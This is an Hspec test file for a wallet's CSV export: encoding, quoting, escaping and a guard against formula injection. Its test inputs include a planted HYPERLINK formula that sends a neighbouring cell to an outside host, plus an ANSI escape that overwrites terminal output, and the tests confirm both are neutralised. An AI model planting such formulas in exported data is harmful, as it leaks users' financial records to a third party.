{-# LANGUAGE OverloadedStrings #-}

-- | How --csv writes a sheet: the bytes of the file, then each kind of
-- cell, and the guard against formulas
module Haskoin.Wallet.Export.CsvSpec (spec) where

import Haskoin.Wallet.Export.Csv (cellField, formulaGuard, sheetCsv)
import Haskoin.Wallet.Export.Sheet (Cell (..), Sheet (..))
import Haskoin.Wallet.TestUtils (seenLocalInCet, seenTime)
import Haskoin.Wallet.Tx.Size (PaidRate (..))
import Test.Hspec

spec :: Spec
spec = do
  -- EF BB BF is U+FEFF, the byte order mark, in UTF-8
  describe "A CSV file of a sheet" $ do
    it "starts with the byte order mark of UTF-8, then the headings, apart by commas" $
      sheetCsv (Sheet ["Path", "Address"] []) `shouldBe` "\xEF\xBB\xBF\&Path,Address\r\n"

    it "ends each line with a carriage return and a line feed, as RFC 4180 has it" $
      sheetCsv (Sheet ["Coins"] [[CountCell 1], [CountCell 2]]) `shouldBe` "\xEF\xBB\xBF\&Coins\r\n1\r\n2\r\n"

    -- 東 is E6 9D B1 in UTF-8, and 京 is E4 BA AC
    it "writes a text of another script in UTF-8" $
      sheetCsv (Sheet ["Label"] [[TextCell "東京"]]) `shouldBe` "\xEF\xBB\xBF\&Label\r\n\xE6\x9D\xB1\xE4\xBA\xAC\r\n"

    it "leaves the field of an empty cell empty, between its commas" $
      sheetCsv (Sheet ["Path", "Label", "Coins"] [[TextCell "/0/1", EmptyCell, CountCell 0]])
        `shouldBe` "\xEF\xBB\xBF\&Path,Label,Coins\r\n/0/1,,0\r\n"

  describe "A cell of a CSV file" $ do
    it "gives an amount in satoshis as a whole number, with a minus sign and no apostrophe for what leaves the account" $
      cellField (SatoshiCell (-41000)) `shouldBe` "-41000"

    -- 8.6 satoshis per virtual byte: 86 with 1 decimal
    it "gives a fee rate as a number with a point before its decimal, and a whole rate without one" $ do
      cellField (RateCell (PaidRate 86 1)) `shouldBe` "8.6"
      cellField (RateCell (PaidRate 10 0)) `shouldBe` "10"

    -- seenTime is 14 Nov 2023 22:13:20 UTC
    it "gives a time in UTC in the form of ISO 8601, to the second" $
      cellField (TimeCell seenTime) `shouldBe` "2023-11-14T22:13:20"

    -- A clock of Central Europe reads 23:13:20 at seenTime
    it "gives a local time as its clock read it, in the same form, without its zone" $
      cellField (LocalTimeCell seenLocalInCet) `shouldBe` "2023-11-14T23:13:20"

    -- The offset starts with a letter, so that it needs no apostrophe
    it "gives the offset of a local time as it is, with no apostrophe in front" $
      cellField (TextCell "UTC+01:00") `shouldBe` "UTC+01:00"

    it "gives a text as it is when it needs no quotes" $
      cellField (TextCell "Rent of October") `shouldBe` "Rent of October"

    it "gives a text with a comma in quotes, its own quotes doubled" $
      cellField (TextCell "Rent, \"flat\" in Lyon") `shouldBe` "\"Rent, \"\"flat\"\" in Lyon\""

    -- A line break kept in the cell would start a line: a label could
    -- then pass for a row of the file to a program that reads lines
    it "gives a text with a line break on one line, the line break written out as the screen writes it" $
      cellField (TextCell "Rent\nOctober") `shouldBe` "Rent\\nOctober"

    it "gives a text with an escape, a tab or a carriage return with each written out" $
      cellField (TextCell "red \ESC[31mALERT\tcr\rOVERWRITE") `shouldBe` "red \\x1b[31mALERT\\tcr\\rOVERWRITE"

    -- A spreadsheet may skip a tab to reach a formula: written out, the
    -- text starts with a backslash, which starts no formula
    it "gives a formula after a tab with the tab written out, and no apostrophe" $
      cellField (TextCell "\t=1+1") `shouldBe` "\\t=1+1"

    -- A label planted to send the cell next to it to a server
    it "gives a formula in a text an apostrophe in front, then quotes it" $
      cellField (TextCell "=HYPERLINK(\"http://example.com/?\"&A2,\"click\")")
        `shouldBe` "\"'=HYPERLINK(\"\"http://example.com/?\"\"&A2,\"\"click\"\")\""

  describe "The guard against formulas" $ do
    it "puts an apostrophe before a text that starts with =, +, - or @" $
      map formulaGuard ["=1+1", "+1", "-1", "@SUM(A1)"]
        `shouldBe` ["'=1+1", "'+1", "'-1", "'@SUM(A1)"]

    it "leaves a text with those characters further on as it is" $
      formulaGuard "Rent = 500 + fees" `shouldBe` "Rent = 500 + fees"
